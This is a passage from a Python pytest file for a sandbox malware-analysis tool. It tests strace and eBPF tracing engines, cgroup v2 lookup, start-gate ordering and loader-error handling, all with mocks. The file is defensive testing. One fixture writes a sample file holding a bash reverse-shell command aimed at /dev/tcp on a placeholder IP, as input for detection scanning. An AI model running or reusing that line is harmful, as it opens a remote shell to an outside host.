"""
Unit and integration tests for --engine=strace|ebpf orchestration.
All Docker and BPF interactions are mocked (no real Docker, no sudo, no BPF).
"""

import os
import sys
from pathlib import Path
from unittest.mock import MagicMock, patch, call
import pytest
from typer.testing import CliRunner

from cli import app
from sandbox.sandbox import (
    check_ebpf_prerequisites,
    find_container_cgroup_id,
    run_sandbox,
    EbpfUnavailable,
    EbpfLoaderError,
    _strip_strace_commands,
)


@pytest.fixture
def runner():
    return CliRunner()


# =========================================================================== #
#  1. CLI Flag Parsing & Validation Tests
# =========================================================================== #


def test_cli_analyze_engine_flag_help(runner):
    """Verify --engine flag is documented in help with default strace."""
    result = runner.invoke(app, ["analyze", "--help"])
    assert result.exit_code == 0
    assert "--engine" in result.stdout
    assert "strace" in result.stdout


def test_cli_check_engine_flag_help(runner):
    """Verify --engine flag is documented in check command help."""
    result = runner.invoke(app, ["check", "--help"])
    assert result.exit_code == 0
    assert "--engine" in result.stdout


def test_cli_analyze_rejects_invalid_engine(runner):
    """Verify analyze rejects an invalid engine choice with exit code 1."""
    result = runner.invoke(app, ["analyze", "dummy-pkg", "--engine=invalid"])
    assert result.exit_code != 0
    assert "Invalid engine 'invalid'" in result.stdout


def test_cli_check_rejects_invalid_engine(runner):
    """Verify check rejects an invalid engine choice with exit code 1."""
    result = runner.invoke(app, ["check", "sample.py", "--engine=invalid"])
    assert result.exit_code != 0
    assert "Invalid engine 'invalid'" in result.stdout


def test_cli_analyze_default_engine_is_strace(runner):
    """Verify analyze defaults to engine='strace' when flag is omitted."""
    with patch("cli.check_docker_preflight"), \
         patch("cli.perform_analysis") as mock_perform, \
         patch("cli.determine_target_type", return_value="pip"):
        mock_perform.return_value = (False, 0.0, {"nodes": []}, {"events": []}, [], [], [], {}, "/tmp/fake.log")
        result = runner.invoke(app, ["analyze", "requests"])
        assert result.exit_code == 0
        assert mock_perform.called
        # Check engine keyword argument passed to perform_analysis
        _, kwargs = mock_perform.call_args
        assert kwargs.get("engine") == "strace"


def test_cli_analyze_explicit_strace(runner):
    """Verify analyze explicitly accepts --engine=strace."""
    with patch("cli.check_docker_preflight"), \
         patch("cli.perform_analysis") as mock_perform, \
         patch("cli.determine_target_type", return_value="pip"):
        mock_perform.return_value = (False, 0.0, {"nodes": []}, {"events": []}, [], [], [], {}, "/tmp/fake.log")
        result = runner.invoke(app, ["analyze", "requests", "--engine=strace"])
        assert result.exit_code == 0
        _, kwargs = mock_perform.call_args
        assert kwargs.get("engine") == "strace"


def test_cli_analyze_ebpf_fails_with_clear_message_on_unsupported_platform(runner):
    """When running --engine=ebpf on non-Linux or without prereqs, fails suggesting --engine=strace."""
    with patch("cli.check_docker_preflight"), \
         patch("sandbox.sandbox.check_ebpf_prerequisites", side_effect=EbpfUnavailable("eBPF engine is only supported on Linux (running on darwin). Suggest using --engine=strace.")):
        result = runner.invoke(app, ["analyze", "requests", "--engine=ebpf"])
        assert result.exit_code == 1
        assert "eBPF Unavailable:" in result.stdout
        assert "Suggest using --engine=strace" in result.stdout


def test_cli_check_ebpf_fails_with_clear_message_on_unsupported_platform(runner):
    """When running check --engine=ebpf without prereqs, fails suggesting --engine=strace."""
    with patch("cli.check_docker_preflight"), \
         patch("sandbox.sandbox.check_ebpf_prerequisites", side_effect=EbpfUnavailable("Kernel BTF (/sys/kernel/btf/vmlinux) is unavailable on this host. Suggest using --engine=strace.")):
        result = runner.invoke(app, ["check", "sample.py", "--engine=ebpf"])
        assert result.exit_code == 1
        assert "eBPF Unavailable:" in result.stdout
        assert "Suggest using --engine=strace" in result.stdout


# =========================================================================== #
#  2. eBPF Prerequisites Validation Tests
# =========================================================================== #


def test_check_ebpf_prerequisites_fails_on_non_linux():
    """Fail with clear message suggesting --engine=strace if platform is not Linux."""
    with patch("sys.platform", "darwin"):
        with pytest.raises(EbpfUnavailable) as exc_info:
            check_ebpf_prerequisites()
        assert "only supported on Linux" in str(exc_info.value)
        assert "Suggest using --engine=strace" in str(exc_info.value)


def test_check_ebpf_prerequisites_fails_on_non_root():
    """Fail with clear message suggesting --engine=strace if not root."""
    with patch("sys.platform", "linux"), \
         patch("os.geteuid", return_value=1000):
        with pytest.raises(EbpfUnavailable) as exc_info:
            check_ebpf_prerequisites()
        assert "requires root privileges" in str(exc_info.value)
        assert "Suggest using --engine=strace" in str(exc_info.value)


def test_check_ebpf_prerequisites_fails_when_btf_unavailable():
    """Fail with clear message suggesting --engine=strace if BTF vmlinux is missing."""
    with patch("sys.platform", "linux"), \
         patch("os.geteuid", return_value=0), \
         patch("os.path.exists", side_effect=lambda p: False if "/sys/kernel/btf/vmlinux" in str(p) else True):
        with pytest.raises(EbpfUnavailable) as exc_info:
            check_ebpf_prerequisites()
        assert "Kernel BTF" in str(exc_info.value)
        assert "Suggest using --engine=strace" in str(exc_info.value)


def test_check_ebpf_prerequisites_fails_when_loader_missing():
    """Fail with clear message suggesting --engine=strace if loader binary not found/executable."""
    with patch("sys.platform", "linux"), \
         patch("os.geteuid", return_value=0), \
         patch("os.path.exists", return_value=True), \
         patch("shutil.which", return_value=None), \
         patch("os.path.isfile", return_value=False):
        with pytest.raises(EbpfUnavailable) as exc_info:
            check_ebpf_prerequisites(loader_path="nonexistent-loader")
        assert "not found or not executable" in str(exc_info.value)
        assert "Suggest using --engine=strace" in str(exc_info.value)


def test_check_ebpf_prerequisites_succeeds_when_all_met():
    """Succeed without error when Linux, root, BTF, and loader are all present."""
    with patch("sys.platform", "linux"), \
         patch("os.geteuid", return_value=0), \
         patch("os.path.exists", return_value=True), \
         patch("shutil.which", return_value="/usr/local/bin/tracetree-loader"):
        # Should not raise
        check_ebpf_prerequisites(loader_path="/usr/local/bin/tracetree-loader")


# =========================================================================== #
#  3. Cgroup v2 Directory & Inode Lookup Tests
# =========================================================================== #


def test_find_container_cgroup_id_via_proc_cgroup():
    """Verify cgroup lookup via /proc/<pid>/cgroup returns directory inode on cgroup v2."""
    mock_container = MagicMock()
    mock_container.id = "test1234"
    mock_container.attrs = {"Id": "test1234", "State": {"Pid": 12345}}

    with patch("sandbox.sandbox._is_cgroup2_filesystem", return_value=True), \
         patch.object(Path, "exists", return_value=True), \
         patch.object(Path, "read_text", return_value="0::/system.slice/docker-test1234.scope\n"), \
         patch.object(Path, "is_dir", return_value=True), \
         patch("os.stat") as mock_stat:
        mock_stat.return_value.st_ino = 987654321
        inode = find_container_cgroup_id(mock_container)
        assert inode == 987654321
        mock_stat.assert_called_with(Path("/sys/fs/cgroup/system.slice/docker-test1234.scope"))


def test_find_container_cgroup_id_fails_if_not_cgroup2fs():
    """Verify RuntimeError is raised with clear message if /sys/fs/cgroup is not cgroup2fs."""
    mock_container = MagicMock()
    mock_container.id = "test1234"
    mock_container.attrs = {"Id": "test1234", "State": {"Pid": 12345}}

    with patch("sandbox.sandbox._is_cgroup2_filesystem", return_value=False):
        with pytest.raises(RuntimeError) as exc_info:
            find_container_cgroup_id(mock_container)
        assert "is not cgroup2fs" in str(exc_info.value)
        assert "--engine=strace" in str(exc_info.value)


def test_find_container_cgroup_id_fails_if_no_host_pid():
    """Verify RuntimeError is raised if State.Pid is missing or 0."""
    mock_container = MagicMock()
    mock_container.id = "test1234"
    mock_container.attrs = {"Id": "test1234", "State": {"Pid": 0}}

    with patch("sandbox.sandbox._is_cgroup2_filesystem", return_value=True):
        with pytest.raises(RuntimeError) as exc_info:
            find_container_cgroup_id(mock_container)
        assert "has no valid host PID" in str(exc_info.value)


def test_find_container_cgroup_id_fails_if_no_cgroup2_entry():
    """Verify RuntimeError is raised if /proc/<pid>/cgroup contains no 0:: line."""
    mock_container = MagicMock()
    mock_container.id = "test1234"
    mock_container.attrs = {"Id": "test1234", "State": {"Pid": 12345}}

    v1_cgroup_content = "1:cpu,cpuacct:/docker/test1234\n2:memory:/docker/test1234\n"

    with patch("sandbox.sandbox._is_cgroup2_filesystem", return_value=True), \
         patch.object(Path, "exists", return_value=True), \
         patch.object(Path, "read_text", return_value=v1_cgroup_content):
        with pytest.raises(RuntimeError) as exc_info:
            find_container_cgroup_id(mock_container)
        assert "No cgroup v2 ('0::') entry found" in str(exc_info.value)


def test_find_container_cgroup_id_fails_if_cgroup_dir_missing():
    """Verify RuntimeError is raised if the resolved cgroup directory does not exist."""
    mock_container = MagicMock()
    mock_container.id = "test1234"
    mock_container.attrs = {"Id": "test1234", "State": {"Pid": 12345}}

    with patch("sandbox.sandbox._is_cgroup2_filesystem", return_value=True), \
         patch.object(Path, "exists", return_value=True), \
         patch.object(Path, "read_text", return_value="0::/system.slice/docker-test1234.scope\n"), \
         patch.object(Path, "is_dir", return_value=False):
        with pytest.raises(RuntimeError) as exc_info:
            find_container_cgroup_id(mock_container)
        assert "does not exist on /sys/fs/cgroup" in str(exc_info.value)


# =========================================================================== #
#  4. Script Stripping & In-Container strace Removal
# =========================================================================== #


def test_strip_strace_commands():
    """Verify in-container strace commands are stripped cleanly for eBPF mode."""
    script = (
        "ip link set eth0 down\n"
        "strace -f -t -e trace=all -yy -s 1000 -o /tmp/strace.log pip install --no-index foo\n"
        "strace -t -f -e trace=file -yy -s 200 -o /tmp/test.log file payload\n"
    )
    stripped = _strip_strace_commands(script)
    assert "strace" not in stripped
    assert "pip install --no-index foo" in stripped
    assert "file payload" in stripped


# =========================================================================== #
#  5. eBPF Path Orchestration With Mocks
# =========================================================================== #


def test_run_sandbox_ebpf_orchestration_flow(tmp_path):
    """
    Test full orchestration in run_sandbox(engine='ebpf'):
    1. Prerequisites checked.
    2. Container started with start gate hold, without in-container strace.
    3. Cgroup id resolved.
    4. EbpfEngine instantiated and started BEFORE gate file is created.
    5. Gate file touched.
    6. Container monitored until exit.
    7. EbpfEngine stopped and parsed_data returned.
    8. Teardown removes container and cleans gate directory.
    """
    mock_docker_client = MagicMock()
    mock_container = MagicMock()
    mock_container.id = "mock_container_abc"
    mock_container.status = "exited"
    mock_container.attrs = {"Id": "mock_container_abc", "State": {"ExitCode": 0, "Pid": 0}}
    mock_docker_client.containers.run.return_value = mock_container
    mock_docker_client.images.get.return_value = True

    execution_order = []

    def mock_ebpf_init(self, cgroup_id, loader_path="tracetree-loader", timeout=None, check_platform=True, framed=None):
        assert cgroup_id == 777777
        assert loader_path == "test-loader"
        assert framed is True
        self.cgroup_id = cgroup_id
        self.loader_path = loader_path
        self.timeout = timeout
        self.framed = framed
        self.proc = MagicMock()

    def mock_ebpf_start(self):
        execution_order.append("ebpf_start")

    def mock_ebpf_read_stream(self, timeout=None):
        execution_order.append("ebpf_read_stream")
        return []

    def mock_ebpf_stop(self, timeout=3.0):
        execution_order.append("ebpf_stop")
        return 0

    def mock_ebpf_get_parsed_data(self):
        execution_order.append("ebpf_get_parsed_data")
        return {"events": [{"type": "EXEC", "comm": "python3"}], "flags": [], "stats": {"events_decoded": 1}}

    # Record container run arguments
    passed_script = []
    def mock_containers_run(*args, **kwargs):
        cmd = kwargs.get("command", [])
        if len(cmd) >= 3:
            passed_script.append(cmd[2])
        execution_order.append("container_run")
        return mock_container

    mock_docker_client.containers.run.side_effect = mock_containers_run

    with patch("docker.from_env", return_value=mock_docker_client), \
         patch("sandbox.sandbox.check_ebpf_prerequisites"), \
         patch("sandbox.sandbox.find_container_cgroup_id", return_value=777777), \
         patch("sandbox.sandbox.EbpfEngine.__init__", mock_ebpf_init), \
         patch("sandbox.sandbox.EbpfEngine.start", mock_ebpf_start), \
         patch("sandbox.sandbox.EbpfEngine.read_stream", mock_ebpf_read_stream), \
         patch("sandbox.sandbox.EbpfEngine.stop", mock_ebpf_stop), \
         patch("sandbox.sandbox.EbpfEngine.get_parsed_data", mock_ebpf_get_parsed_data), \
         patch("pathlib.Path.touch", side_effect=lambda: execution_order.append("gate_touched")):

        log_path, parsed = run_sandbox(
            "dummy_pkg",
            target_type="pip",
            engine="ebpf",
            loader_path="test-loader",
        )

        assert Path(log_path).exists() or "_ebpf.json" in str(log_path)
        assert parsed["stats"]["events_decoded"] == 1
        assert len(parsed["events"]) == 1

        # Check script contained start gate hold and NO in-container strace command
        assert len(passed_script) == 1
        assert "tracetree_gate/start" in passed_script[0]
        assert "strace -f -t -e" not in passed_script[0]

        # Verify exact ordering: container_run -> ebpf_start -> gate_touched -> ebpf_stop -> ebpf_get_parsed_data
        assert "container_run" in execution_order
        assert "ebpf_start" in execution_order
        assert "gate_touched" in execution_order
        assert "ebpf_stop" in execution_order
        idx_container = execution_order.index("container_run")
        idx_start = execution_order.index("ebpf_start")
        idx_gate = execution_order.index("gate_touched")
        idx_stop = execution_order.index("ebpf_stop")

        assert idx_container < idx_start < idx_gate < idx_stop

        # Container removal teardown
        mock_container.remove.assert_called_with(force=True)


def test_run_sandbox_ebpf_teardown_when_container_dies_early():
    """Verify clean teardown if container exits immediately or errors."""
    mock_docker_client = MagicMock()
    mock_container = MagicMock()
    mock_container.id = "c_early_die"
    mock_container.status = "exited"
    mock_container.attrs = {"Id": "c_early_die", "State": {"ExitCode": 137, "Pid": 0}}
    mock_docker_client.containers.run.return_value = mock_container

    stopped = []

    with patch("docker.from_env", return_value=mock_docker_client), \
         patch("sandbox.sandbox.check_ebpf_prerequisites"), \
         patch("sandbox.sandbox.find_container_cgroup_id", return_value=12345), \
         patch("sandbox.sandbox.EbpfEngine.start"), \
         patch("sandbox.sandbox.EbpfEngine.read_stream"), \
         patch("sandbox.sandbox.EbpfEngine.stop", side_effect=lambda: stopped.append(True)), \
         patch("sandbox.sandbox.EbpfEngine.get_parsed_data", return_value={"events": [], "flags": ["early exit"], "stats": {}}):

        log_path, parsed = run_sandbox(
            "dummy_pkg",
            target_type="pip",
            engine="ebpf",
        )

        assert mock_container.remove.called
        assert len(stopped) > 0


def test_run_sandbox_strace_unaltered_behavior():
    """Verify engine='strace' maintains unchanged behavior and returns string log path."""
    mock_docker_client = MagicMock()
    mock_container = MagicMock()
    mock_container.id = "c_strace"
    mock_container.status = "exited"
    mock_container.attrs = {"Id": "c_strace", "State": {"ExitCode": 0}}
    mock_docker_client.containers.run.return_value = mock_container

    # Mock get_archive to return a tar containing a dummy strace log
    import io
    import tarfile

    tar_stream = io.BytesIO()
    with tarfile.open(fileobj=tar_stream, mode="w") as tar:
        data = b"1234 10:00:00 execve(\"/bin/ls\", [\"ls\"], 0x0) = 0\n" * 5
        ti = tarfile.TarInfo(name="strace.log")
        ti.size = len(data)
        tar.addfile(ti, io.BytesIO(data))
    tar_stream.seek(0)

    mock_container.get_archive.return_value = ([tar_stream.getvalue()], {})

    with patch("docker.from_env", return_value=mock_docker_client):
        res = run_sandbox("test_pkg", target_type="pip", engine="strace")
        assert isinstance(res, str)
        assert res.endswith("_strace.log")


# =========================================================================== #
#  6. eBPF Start Gate, Loader Stderr & Bounded Buffer Tests (MOCKED)
# =========================================================================== #


import io
import queue
import threading
import time


class _MockPipeReader(io.RawIOBase):
    """Thread-safe pipe reader to simulate loader stderr stream."""

    def __init__(self):
        self._queue = queue.Queue()
        self._closed = threading.Event()

    def write_chunk(self, data: bytes):
        self._queue.put(data)

    def close(self):
        self._closed.set()
        self._queue.put(b"")
        super().close()

    def read(self, size=-1):
        while not self._closed.is_set():
            try:
                chunk = self._queue.get(timeout=0.05)
                return chunk
            except queue.Empty:
                continue
        try:
            return self._queue.get_nowait()
        except queue.Empty:
            return b""


def test_cli_analyze_accepts_loader_path_option(runner):
    """
    MOCKED: Verify analyze CLI command exposes --loader-path option and
    forwards it to check_ebpf_prerequisites and perform_analysis.
    Proves nothing about a real kernel loader.
    """
    result = runner.invoke(app, ["analyze", "--help"])
    assert result.exit_code == 0
    assert "--loader-path" in result.stdout
    assert "tracetree-loader" in result.stdout

    with patch("cli.check_docker_preflight"), \
         patch("sandbox.sandbox.check_ebpf_prerequisites") as mock_check, \
         patch("cli.perform_analysis") as mock_perform, \
         patch("cli.determine_target_type", return_value="pip"):
        mock_perform.return_value = (False, 0.0, {"nodes": []}, {"events": []}, [], [], [], {}, "/tmp/fake_ebpf.json")
        res = runner.invoke(app, [
            "analyze", "requests",
            "--engine=ebpf",
            "--loader-path=/custom/path/tracetree-loader",
        ])
        assert res.exit_code == 0
        mock_check.assert_called_with(loader_path="/custom/path/tracetree-loader")
        _, kwargs = mock_perform.call_args
        assert kwargs.get("engine") == "ebpf"
        assert kwargs.get("loader_path") == "/custom/path/tracetree-loader"


def test_ebpf_gate_file_not_created_before_attach_line():
    """
    MOCKED: Verifies that during run_sandbox() the container start gate file
    is NOT created before the loader outputs the attach confirmation line.
    Proves nothing about a real kernel loader.
    """
    mock_docker_client = MagicMock()
    mock_container = MagicMock()
    mock_container.id = "c_attach_gate"
    mock_container.status = "exited"
    mock_container.attrs = {"Id": "c_attach_gate", "State": {"ExitCode": 0, "Pid": 1234}}
    mock_docker_client.containers.run.return_value = mock_container

    touches = []
    attach_line_emitted = threading.Event()
    gate_state_before_attach = []

    pipe_reader = _MockPipeReader()

    class MockLoaderProc:
        def __init__(self, *args, **kwargs):
            self.stdout = io.BytesIO()
            self.stderr = pipe_reader
            self.returncode = 0
            self._poll = None

        def poll(self):
            return self._poll

        def terminate(self):
            self._poll = 0
            pipe_reader.close()

        def kill(self):
            self._poll = 0
            pipe_reader.close()

        def wait(self, timeout=None):
            return 0

    def monitored_touch(*args, **kwargs):
        touches.append(True)
        gate_state_before_attach.append(attach_line_emitted.is_set())

    def emitter():
        time.sleep(0.15)
        attach_line_emitted.set()
        pipe_reader.write_chunk(b"[loader] Attached and monitoring cgroup 99999. Streaming events to stdout...\n")

    thread = threading.Thread(target=emitter, daemon=True)
    thread.start()

    with patch("docker.from_env", return_value=mock_docker_client), \
         patch("sandbox.sandbox.check_ebpf_prerequisites"), \
         patch("sandbox.sandbox.find_container_cgroup_id", return_value=99999), \
         patch("subprocess.Popen", return_value=MockLoaderProc()), \
         patch("pathlib.Path.touch", side_effect=monitored_touch):

        log_path, parsed = run_sandbox(
            "dummy_pkg",
            target_type="pip",
            engine="ebpf",
            loader_path="fake-loader",
        )

        assert len(touches) == 1
        assert gate_state_before_attach == [True]
        mock_container.remove.assert_called_with(force=True)


def test_ebpf_start_timeout_never_creates_gate():
    """
    MOCKED: Verifies that if the loader times out waiting for attach confirmation,
    EbpfLoaderError is raised, the loader is killed, and the gate file is NEVER created.
    Proves nothing about a real kernel loader.
    """
    mock_docker_client = MagicMock()
    mock_container = MagicMock()
    mock_container.id = "c_timeout_gate"
    mock_container.status = "running"
    mock_container.attrs = {"Id": "c_timeout_gate", "State": {"ExitCode": 0, "Pid": 1234}}
    mock_docker_client.containers.run.return_value = mock_container

    touches = []
    pipe_reader = _MockPipeReader()

    class MockHangingProc:
        def __init__(self, *args, **kwargs):
            self.stdout = io.BytesIO()
            self.stderr = pipe_reader
            self.returncode = 0
            self._poll = None
            self.terminated = False

        def poll(self):
            return self._poll

        def terminate(self):
            self.terminated = True
            self._poll = -15
            pipe_reader.close()

        def kill(self):
            self._poll = -9
            pipe_reader.close()

        def wait(self, timeout=None):
            return self._poll or 0

    hanging_proc = MockHangingProc()

    def monitored_touch(path_obj, *args, **kwargs):
        if "start" in path_obj.name:
            touches.append(str(path_obj))
        return path_obj

    pipe_reader.write_chunk(b"Initializing BPF maps...\nLoading BPF program...\n")

    with patch("docker.from_env", return_value=mock_docker_client), \
         patch("sandbox.sandbox.check_ebpf_prerequisites"), \
         patch("sandbox.sandbox.find_container_cgroup_id", return_value=99999), \
         patch("subprocess.Popen", return_value=hanging_proc), \
         patch("pathlib.Path.touch", side_effect=monitored_touch):

        from sandbox.sandbox import EbpfEngine
        orig_init = EbpfEngine.__init__

        def fast_timeout_init(self, *args, **kwargs):
            kwargs["attach_timeout"] = 0.2
            orig_init(self, *args, **kwargs)

        with patch.object(EbpfEngine, "__init__", fast_timeout_init):
            with pytest.raises(EbpfLoaderError) as exc_info:
                run_sandbox(
                    "dummy_pkg",
                    target_type="pip",
                    engine="ebpf",
                    loader_path="fake-loader",
                )

            assert "timed out" in str(exc_info.value)
            assert "Initializing BPF maps" in str(exc_info.value)
            assert len(touches) == 0
            assert hanging_proc.terminated is True
            mock_container.remove.assert_called_with(force=True)


def test_ebpf_loader_early_exit_before_attach():
    """
    MOCKED: Verifies that if the loader exits prematurely before emitting the attach line,
    EbpfLoaderError is raised with captured stderr and exit code, and gate file is never created.
    Proves nothing about a real kernel loader.
    """
    mock_docker_client = MagicMock()
    mock_container = MagicMock()
    mock_container.id = "c_early_exit"
    mock_container.status = "running"
    mock_container.attrs = {"Id": "c_early_exit", "State": {"ExitCode": 0, "Pid": 1234}}
    mock_docker_client.containers.run.return_value = mock_container

    touches = []
    pipe_reader = _MockPipeReader()

    class MockEarlyExitProc:
        def __init__(self, *args, **kwargs):
            self.stdout = io.BytesIO()
            self.stderr = pipe_reader
            self.returncode = 1
            self.terminated = False

        def poll(self):
            return 1

        def terminate(self):
            self.terminated = True

        def kill(self):
            pass

        def wait(self, timeout=None):
            return 1

    pipe_reader.write_chunk(b"Error: Failed to attach BPF program: Operation not permitted\n")
    pipe_reader.close()

    def monitored_touch(path_obj, *args, **kwargs):
        if "start" in path_obj.name:
            touches.append(str(path_obj))
        return path_obj

    with patch("docker.from_env", return_value=mock_docker_client), \
         patch("sandbox.sandbox.check_ebpf_prerequisites"), \
         patch("sandbox.sandbox.find_container_cgroup_id", return_value=99999), \
         patch("subprocess.Popen", return_value=MockEarlyExitProc()), \
         patch("pathlib.Path.touch", side_effect=monitored_touch):

        with pytest.raises(EbpfLoaderError) as exc_info:
            run_sandbox(
                "dummy_pkg",
                target_type="pip",
                engine="ebpf",
                loader_path="fake-loader",
            )

        err_msg = str(exc_info.value)
        assert "exited prematurely with code 1" in err_msg
        assert "Operation not permitted" in err_msg
        assert len(touches) == 0
        mock_container.remove.assert_called_with(force=True)


def test_ebpf_stderr_flood_no_deadlock():
    """
    MOCKED: Verifies background stderr drain thread continuously drains stderr
    without pipe deadlock when loader floods >64 KB (200 KB) of stderr, and
    stats['loader_stderr'] keeps bounded head and tail.
    Proves nothing about a real kernel loader.
    """
    from monitor.ebpf_engine import EbpfEngine

    pipe_reader = _MockPipeReader()

    class MockFloodProc:
        def __init__(self):
            self.stdout = io.BytesIO()
            self.stderr = pipe_reader
            self.returncode = 0

        def poll(self):
            return None

        def terminate(self):
            pass

        def kill(self):
            pass

        def wait(self, timeout=None):
            return 0

    proc = MockFloodProc()

    pipe_reader.write_chunk(b"[loader] Attached and monitoring cgroup 123. Streaming events to stdout...\n")

    with patch("subprocess.Popen", return_value=proc):
        engine = EbpfEngine(cgroup_id=123, check_platform=False)
        engine.start(attach_timeout=2.0)

        # Flood 200 KB of stderr data (50 chunks * 4096 bytes)
        flood_chunk = b"E" * 4096
        for i in range(50):
            pipe_reader.write_chunk(flood_chunk)

        pipe_reader.close()

        t0 = time.monotonic()
        exit_code = engine.stop(timeout=2.0)
        elapsed = time.monotonic() - t0

        assert elapsed < 1.0, f"stop() deadlocked or took too long: {elapsed}s"
        captured = engine.stats["loader_stderr"]
        assert len(captured) > 0
        assert "bytes omitted" in captured
        assert captured.startswith("[loader] Attached")


def test_container_early_exit_before_cgroup_resolution():
    """
    MOCKED: Verifies that if the container exits before find_container_cgroup_id()
    can locate its cgroup v2 directory, run_sandbox() returns a clean failure result
    instead of raising a bare RuntimeError, and writes the error JSON log.
    Proves nothing about a real kernel loader.
    """
    mock_docker_client = MagicMock()
    mock_container = MagicMock()
    mock_container.id = "c_exited_early"
    mock_container.status = "exited"
    mock_container.attrs = {"Id": "c_exited_early", "State": {"ExitCode": 137, "Status": "exited"}}
    mock_docker_client.containers.run.return_value = mock_container

    with patch("docker.from_env", return_value=mock_docker_client), \
         patch("sandbox.sandbox.check_ebpf_prerequisites"), \
         patch("sandbox.sandbox.find_container_cgroup_id", side_effect=RuntimeError("Could not locate cgroup v2 directory")):

        res = run_sandbox(
            "dummy_pkg",
            target_type="pip",
            engine="ebpf",
            loader_path="fake-loader",
        )

        assert isinstance(res, tuple)
        log_path, error_data = res
        assert Path(log_path).exists()
        assert "_ebpf.json" in str(log_path)
        assert error_data["stats"]["container_exit_code"] == 137
        assert any("Container exited before cgroup v2 directory" in e for e in error_data["stats"]["errors"])
        mock_container.remove.assert_called_with(force=True)


# =========================================================================== #
#  7. CLI check --loader-path, Failure Exit Codes & eBPF YARA/N-gram Pipeline
# =========================================================================== #


def test_cli_check_accepts_and_forwards_loader_path(runner, tmp_path):
    """Verify check --engine=ebpf --loader-path forwards loader_path to prereqs and run_sandbox."""
    sample = tmp_path / "sample.sh"
    sample.write_text("#!/bin/sh\necho ok\n", encoding="utf-8")

    with patch("cli.check_docker_preflight"), \
         patch("sandbox.sandbox.check_ebpf_prerequisites") as mock_check, \
         patch("cli.run_sandbox") as mock_run, \
         patch("graph.builder.build_cascade_graph", return_value={"nodes": [], "edges": [], "stats": {}}), \
         patch("ml.detector.detect_anomaly") as mock_detect:
        from ml.detector import AnomalyVerdict
        mock_detect.return_value = AnomalyVerdict(False, 5.0, None, [])
        mock_run.return_value = (str(tmp_path / "sample_ebpf.json"), {"events": [{"type": "execve", "target": "/bin/echo"}], "processes": {}, "flags": []})
        res = runner.invoke(
            app,
            ["check", str(sample), "--engine=ebpf", "--loader-path=/custom/loader"],
        )

    assert res.exit_code == 0
    mock_check.assert_called_once_with(loader_path="/custom/loader")
    _, kwargs = mock_run.call_args
    assert kwargs["engine"] == "ebpf"
    assert kwargs["loader_path"] == "/custom/loader"


def test_cli_check_exits_nonzero_on_sandbox_failure(runner, tmp_path):
    """Verify check exits non-zero when eBPF or strace sandbox fails or returns container_exit_code with empty events."""
    sample = tmp_path / "sample.sh"
    sample.write_text("#!/bin/sh\nexit 1\n", encoding="utf-8")

    with patch("cli.check_docker_preflight"), \
         patch("sandbox.sandbox.check_ebpf_prerequisites"), \
         patch("cli.run_sandbox", return_value=("", {})):
        res_empty = runner.invoke(app, ["check", str(sample), "--engine=ebpf"])
    assert res_empty.exit_code != 0

    err_payload = {
        "events": [],
        "flags": [],
        "stats": {"events_decoded": 0, "container_exit_code": 137},
    }
    with patch("cli.check_docker_preflight"), \
         patch("sandbox.sandbox.check_ebpf_prerequisites"), \
         patch("cli.run_sandbox", return_value=(str(tmp_path / "err_ebpf.json"), err_payload)):
        res_exit = runner.invoke(app, ["check", str(sample), "--engine=ebpf"])
    assert res_exit.exit_code != 0

    with patch("cli.check_docker_preflight"), \
         patch("cli.run_sandbox", return_value=""):
        res_strace = runner.invoke(app, ["check", str(sample), "--engine=strace"])
    assert res_strace.exit_code != 0


def test_cli_analyze_exits_nonzero_on_run_sandbox_failure(runner, tmp_path, monkeypatch):
    """Verify analyze exits 1 on run_sandbox '' / EbpfLoaderError / container_exit_code with empty events."""
    monkeypatch.chdir(tmp_path)

    with patch("cli.check_docker_preflight"), \
         patch("cli.determine_target_type", return_value="pip"), \
         patch("sandbox.sandbox.run_sandbox", return_value=""):
        res_strace_fail = runner.invoke(app, ["analyze", "broken-pkg"])
    assert res_strace_fail.exit_code != 0
    assert "CLEAN" not in res_strace_fail.stdout

    err_log = tmp_path / "broken_pip_ebpf.json"
    err_log.write_text("{}", encoding="utf-8")
    err_payload = {
        "events": [],
        "flags": [],
        "stats": {"events_decoded": 0, "container_exit_code": 137},
    }
    with patch("cli.check_docker_preflight"), \
         patch("sandbox.sandbox.check_ebpf_prerequisites"), \
         patch("cli.determine_target_type", return_value="pip"), \
         patch("sandbox.sandbox.run_sandbox", return_value=(str(err_log), err_payload)):
        res_ebpf_exit = runner.invoke(app, ["analyze", "broken-pkg", "--engine=ebpf"])
    assert res_ebpf_exit.exit_code != 0
    assert "CLEAN" not in res_ebpf_exit.stdout

    with patch("cli.check_docker_preflight"), \
         patch("sandbox.sandbox.check_ebpf_prerequisites"), \
         patch("cli.determine_target_type", return_value="pip"), \
         patch("sandbox.sandbox.run_sandbox", side_effect=EbpfLoaderError("loader crashed")):
        res_loader_err = runner.invoke(app, ["analyze", "broken-pkg", "--engine=ebpf"])
    assert res_loader_err.exit_code != 0
    assert "CLEAN" not in res_loader_err.stdout


def test_perform_analysis_ebpf_skips_json_yara_scans_qdir_and_uses_event_ngrams(tmp_path):
    """
    Verify perform_analysis(engine='ebpf'):
    - Passes log_path=None and package_dir=<qdir> from *_ebpf.qdir to scan_with_yara
    - Computes syscall n-grams via extract_ngrams_from_events instead of parsing *_ebpf.json as strace
    """
    from rich.console import Console
    from rich.progress import Progress
    from cli import perform_analysis

    logs_dir = tmp_path / "logs"
    logs_dir.mkdir()
    ebpf_json = logs_dir / "demo_pip_ebpf.json"
    ebpf_json.write_text('{"events": [{"type": "execve"}]}', encoding="utf-8")

    qdir = tmp_path / ".tracetree" / "quarantine" / "demo_pip_ebpf"
    qdir.mkdir(parents=True)
    (qdir / "payload.py").write_text('os.system("/bin/bash -i >& /dev/tcp/198.51.100.88/4444")\n', encoding="utf-8")
    ebpf_json.with_suffix(".qdir").write_text(str(qdir), encoding="utf-8")

    parsed_ebpf = {
        "processes": {
            "101": {
                "pid": "101",
                "command": "python3",
                "type": "process",
                "children": [],
                "network": ["93.184.216.34:443"],
                "files": ["/etc/hosts"],
                "syscall_counts": {"execve": 1, "openat": 1, "connect": 1},
            }
        },
        "parent_map": {},
        "events": [
            {"pid": "101", "type": "execve", "target": "/usr/bin/python3", "severity": 0.0, "phase": "post_exec", "relative_ms": 0.0, "sequence_id": 1},
            {"pid": "101", "type": "openat", "target": "/etc/hosts", "severity": 0.0, "phase": "post_exec", "relative_ms": 1.0, "sequence_id": 2, "details": {}},
            {"pid": "101", "type": "connect", "target": "93.184.216.34:443", "severity": 0.0, "phase": "post_exec", "relative_ms": 2.0, "sequence_id": 3, "details": {"category": "public", "risk_score": 0.0}},
        ],
        "flags": [],
        "network_destinations": ["93.184.216.34:443"],
